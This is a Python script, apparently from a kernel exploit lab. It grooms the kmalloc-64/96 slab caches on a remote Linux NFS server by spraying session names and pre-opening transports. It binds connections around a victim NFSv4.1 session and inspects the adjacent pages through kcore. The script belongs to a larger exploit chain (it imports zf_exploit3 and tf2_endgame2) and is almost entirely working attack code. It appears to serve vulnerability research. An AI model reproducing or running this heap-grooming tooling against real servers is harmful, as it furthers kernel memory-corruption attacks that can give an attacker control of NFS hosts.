#!/usr/bin/env python3
"""order_probe2: kcore-instrumented grooming variants for page+1 == kmalloc-64.

Modes (groom the k64/k128 page stream around the victim slot page X):
  post   : victim (no conns) then bind N fresh transports       [baseline]
  pre    : pre-open N transports (xprt allocated) -> victim -> bind them
  pre64  : pre-open N transports -> re-saturate k64 with names -> victim -> bind
  after  : pre-open N transports -> victim -> saturate k64 -> bind
  none   : victim (no conns) only
All knobs env: O2_MODE, O2_N, O2_FIX64, O2_SAC, O2_GUARD.
Root + TF_KC=1.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
MODE = os.environ.get("O2_MODE", "pre")
N = int(os.environ.get("O2_N", "64"))
FIX = int(os.environ.get("O2_FIX64", "2600"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ["SAC"] = os.environ.get("O2_SAC", "1")
os.environ["GUARD"] = os.environ.get("O2_GUARD", "1")
os.environ["TF_SPRAY"] = os.environ.get("O2_TFSPRAY", "0")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import e1_tmpbuf as E      # noqa: E402

K = T.KCX
TAG = int(os.environ.get("O2_TAG", "0x4f500000"), 0)
BINDOP = 0x44          # OP_BIND_CONN_TO_SESSION


def page_info(pg):
    try:
        p = K.page(pg)
    except Exception:                                    # noqa: BLE001
        return "unmapped", None
    if not p or (p["inuse"] == 0 and p["objects"] == 0):
        return "free/pt", p
    known = {42: "k96", 64: "k64", 32: "k128", 21: "k192", 16: "k256",
             8: "k512", 4: "k1k", 2: "k2k", 1: "k4k", 512: "k8",
             256: "k16", 128: "k32"}
    return known.get(p["objects"], "obj%d" % p["objects"]), p


def page_meta(pg):
    try:
        pfn = (pg - T.PAGE_OFF) >> 12
        hdr = K.read(T.VMEMMAP + pfn * 64, 64)
    except Exception:                                    # noqa: BLE001
        return {}
    flags = struct.unpack_from("<Q", hdr, 0)[0]
    ref = struct.unpack_from("<I", hdr, 0x1C)[0]
    u = struct.unpack_from("<I", hdr, 0x28)[0]
    return dict(flags=hex(flags), slab=bool(flags & 0x80), ref=ref,
                inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF)


def content(pg):
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                    # noqa: BLE001
        return dict(err=1)
    canon = sum(1 for i in range(0, 0xFF8, 8)
                if 0xFFFF800000000000 <=
                struct.unpack_from("<Q", mem, i)[0] < 0xFFFFFF0000000000)
    return dict(canon=canon, nz=sum(1 for b in mem if b))


def walk_conns(sl):
    head = sl + 0x98
    out = []
    try:
        p = K.q(head)
    except Exception:                                    # noqa: BLE001
        return out
    for _ in range(300):
        if p == head or not (0xFFFF800000000000 <= p < 0xFFFFFF0000000000):
            break
        out.append(p)
        try:
            p = K.q(p)
        except Exception:                                # noqa: BLE001
            break
    return out


def bind(sock, sid):
    return sock.call(Z.compound(b"", [Z.p32(BINDOP) + sid + Z.p32(1)
                                      + Z.p32(0)]), label="o2bind")


def main():
    ch = T._new_chain()
    ch.fill96(why="o2")
    try:
        ch.ensure_saturated(rounds=4, why="o2")
    except Exception as _e:                              # noqa: BLE001
        print("[o2] ensure_saturated: %r" % (_e,), flush=True)
    import tf2_chain as _TC
    _si = _TC.slabinfo()
    print("[o2] slab96=%r slab64=%r" %
          (_si.get("kmalloc-96"), _si.get("kmalloc-64")), flush=True)
    pre = []
    if MODE in ("pre", "pre64", "after"):
        for i in range(N):
            try:
                t = Z.Transport(HOST, PORT, ch.stats, "o2pre")
            except Exception:                            # noqa: BLE001
                break
            try:
                t.call(Z.compound(b"", []), label="o2null")   # create xprt
            except Exception:                            # noqa: BLE001
                pass
            pre.append(t)
        print("[o2] pre-open %d" % len(pre), flush=True)
    if MODE in ("post", "pre", "none", "after", "chase"):
        if FIX:
            _s, made = E.spray_names(ch, FIX, tag=TAG, sock=ch.cn)
            print("[o2] names %d free64=%s" %
                  (made, E.slab_free("kmalloc-64")), flush=True)
    if MODE in ("inject", "inject_nosac"):
        def patched(n=None, label=""):
            _s, made = E.spray_names(ch, FIX, tag=TAG, sock=ch.cn)
            print("[o2] inject names %d free64=%s (%s)" %
                  (made, E.slab_free("kmalloc-64"), label), flush=True)
            return made
        ch.gi_groom = patched
    cs_log = []
    _orig_cs = ch.cn.create_session
    def _logged(cached, maxreqs, label="create_session"):
        _sid, _c, _r = _orig_cs(cached, maxreqs, label)
        try:
            _sl = K.sess(_sid)
            _pg = (K.q(_sl + 176) & ~0xFFF) if _sl else None
        except Exception:                                # noqa: BLE001
            _pg = None
        cs_log.append((label, _sid.hex(), _pg))
        return _sid, _c, _r
    ch.cn.create_session = _logged
    sid = T.build_victim(ch, None, index=96)
    sl = K.sess(sid)
    print("[o2] sid=%s sess=%s" % (sid.hex()[:12],
                                   "None" if sl is None else hex(sl)),
          flush=True)
    if MODE in ("pre64", "after"):
        _s, made = E.spray_names(ch, FIX, tag=TAG, sock=ch.cn)
        print("[o2] post names %d free64=%s" %
              (made, E.slab_free("kmalloc-64")), flush=True)
    if pre:
        ok = 0
        for t in pre:
            try:
                st, body, _f = bind(t, sid)
                s2, ops = Z.walk(body)
                if st == Z.E_OK and ops and not ops[0][1]:
                    ok += 1
            except Exception:                            # noqa: BLE001
                pass
        print("[o2] bound %d/%d" % (ok, len(pre)), flush=True)
    if not sl:
        T._drop_chain(ch)
        return 1
    slots = [K.q(sl + 176 + 8 * i) for i in range(42)]
    if os.environ.get("O2_POSTSESS"):
        psid, _pc, _pr = ch.cn.create_session(Z.MAXRESP_CACHED, 42, "post")
        _psl = K.sess(psid)
        _ppg = (_psl & ~0xFFF) if _psl else None
        print("[o2] post sid=%s sess=%s page=%s" %
              (psid.hex()[:12], hex(_psl) if _psl else None,
               hex(_ppg) if _ppg else None), flush=True)
        _pg1 = (slots[0] & ~0xFFF) + 0x1000
        try:
            _mem = K.read(_pg1, 0x1000)
            _pos = _mem.find(psid)
            print("[o2] post sid in X+1 at %s  sesspage-X=%s" %
                  (hex(_pos) if _pos >= 0 else None,
                   (("%+d" % ((_ppg - (slots[0] & ~0xFFF)) // 0x1000))
                    if _ppg else None)), flush=True)
        except Exception as _e:                          # noqa: BLE001
            print("[o2] post read: %r" % (_e,), flush=True)
    X = slots[0] & ~0xFFF
    for _lab, _sid, _pg in cs_log:
        print("[o2] cs %-10s %s page=%s d=%s" %
              (_lab, _sid, hex(_pg) if _pg else None,
               ("%+d" % ((_pg - X) // 0x1000)) if _pg else "gone"),
              flush=True)
    print("[o2] X=%#x pages=%d sess=%#x cls=%s" %
          (X, len({a & ~0xFFF for a in slots}), sl & ~0xFFF,
           page_info(sl & ~0xFFF)[0]), flush=True)
    if MODE == "chase":
        B = int(os.environ.get("O2_BATCH", "64"))
        R = int(os.environ.get("O2_ROUNDS", "16"))
        for r in range(R):
            _s, made = E.spray_names(ch, B, tag=TAG + ((r + 1) << 12),
                                     sock=ch.cn)
            cls, pg = page_info(X + 0x1000)
            cc = content(X + 0x1000)
            print("[o2] chase r=%d made=%d X+1 cls=%s meta=%s c=%s" %
                  (r, made, cls, page_meta(X + 0x1000), cc), flush=True)
            if cls in ("k64", "k96", "k128", "k256"):
                break
        T._drop_chain(ch)
        return 0
    if os.environ.get("O2_SIDS"):
        try:
            _mem = K.read(X + 0x1000, 0x1000)
        except Exception as _e:                          # noqa: BLE001
            _mem = b""
        _known = [("victim", sid)]
        _known += [("fill%d" % i, z) for i, z in enumerate(
            getattr(ch, "fill_sids", []))]
        _known += [("guard%d" % i, z) for i, z in enumerate(
            getattr(ch, "guard_sids", []))]
        _known += [("cs:" + _l, bytes.fromhex(_h))
                   for _l, _h, _pg in cs_log if len(_h) == 32]
        _seen = set()
        for _lab, _z in _known:
            if _z in _seen or len(_z) != 16:
                continue
            _seen.add(_z)
            _p = _mem.find(_z)
            if _p < 0:
                continue
            _so = _p - 0x38
            _conns = None
            try:
                if _so >= 0:
                    _head = X + 0x1000 + _so + 0x98
                    _q = struct.unpack_from("<Q", _mem, _so + 0x98)[0]
                    _conns = hex(_q)
            except Exception:                            # noqa: BLE001
                _conns = None
            print("[o2] SID %-8s at X+1+%#x struct=%#x conns=%s" %
                  (_lab, _p, _so, _conns), flush=True)
    for d in range(-2, 6):
        cls, p = page_info(X + d * 0x1000)
        print("[o2] X%+d %#x cls=%s p=%s c=%s" %
              (d, X + d * 0x1000, cls, p, content(X + d * 0x1000)), flush=True)
    conns = walk_conns(sl)
    pg = {}
    for c in conns:
        pg.setdefault(c & ~0xFFF, []).append(c & 0xFFF)
    print("[o2] conns=%d pages=%d" % (len(conns), len(pg)), flush=True)
    for p in sorted(pg):
        print("[o2] connpage %#x d=%+d cls=%s n=%d" %
              (p, (p - X) // 0x1000, page_info(p)[0], len(pg[p])), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
